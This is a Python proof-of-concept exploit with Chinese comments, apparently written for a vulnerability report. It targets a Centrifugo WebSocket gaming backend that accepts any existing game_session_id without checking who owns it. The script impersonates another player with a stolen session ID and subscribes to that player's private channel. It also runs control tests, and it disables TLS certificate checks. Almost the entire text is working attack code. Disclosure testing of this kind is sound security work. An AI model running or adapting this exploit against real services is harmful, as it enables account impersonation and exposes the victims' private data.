# Centrifugo connect 仅校验 game_session_id 存在性、不校验归属 → 冒充他人玩家
# 实测目标：wss://<centrifugo-host>/connection/websocket（Centrifugo 6.6.4 PRO）
# 依赖：pip install websocket-client

import json
import ssl
import websocket

WS_URL = "wss://<centrifugo-host>/connection/websocket"
PROXY_HOST = "127.0.0.1"   # 本机系统代理（如无则置 None，直连）
PROXY_PORT = 21104

# 自己的会话（对照组）与他人会话（从 launch URL ?casinoSessionId= / 历史流量取得）
MY_SESSION = "<MY_GAME_SESSION_ID>"
VICTIM_SESSION = "<VICTIM_GAME_SESSION_ID>"
VICTIM_PLAYER = "<VICTIM_PLAYER_ID>"   # 第 2 步回显得到后再用于第 3 步


def connect(session_id, proxy=True):
    kw = dict(
        subprotocols=["centrifuge-json"],
        sslopt={"cert_reqs": ssl.CERT_NONE},
        timeout=10,
    )
    if proxy and PROXY_HOST:
        kw.update(
            http_proxy_host=PROXY_HOST,
            http_proxy_port=PROXY_PORT,
            proxy_type="http",
        )
    ws = websocket.create_connection(WS_URL, **kw)
    # 第 1 帧：connect，只带 game_session_id
    ws.send(json.dumps({"id": 1, "connect": {"data": {"game_session_id": session_id}}}))
    resp = json.loads(ws.recv())
    return ws, resp


def main():
    # ── 对照 1：自己的 session ──
    ws, r = connect(MY_SESSION)
    print("[mine]  ", r)
    my_player = r.get("connect", {}).get("data", {}).get("player_id")

    # ── 冒充：他人 session ──
    ws2, r2 = connect(VICTIM_SESSION)
    print("[victim]", r2)
    victim_player = r2.get("connect", {}).get("data", {}).get("player_id")
    assert victim_player and victim_player != my_player, "未拿到他人 player_id"

    # ── 订阅他人私有频道（用冒充的连接）──
    ws2.send(json.dumps({"id": 2, "subscribe": {"channel": "player:" + victim_player}}))
    print("[sub-as-victim]", ws2.recv())      # 期望 {"id":2,"subscribe":{}}

    # ── 对照 2：用自己身份订阅同一频道 → 应被拒 ──
    ws.send(json.dumps({"id": 3, "subscribe": {"channel": "player:" + victim_player}}))
    print("[sub-as-myself]", ws.recv())       # 期望 error 2003 cannot subscribe to other player's channel

    # ── 对照 3：伪造不存在的 session → 应 1002 ──
    wsf, rf = connect("00000000-0000-0000-0000-000000000000")
    print("[forged] ", rf)                    # 期望 error 1002 authentication failed

    ws.close(); ws2.close(); wsf.close()


if __name__ == "__main__":
    main()
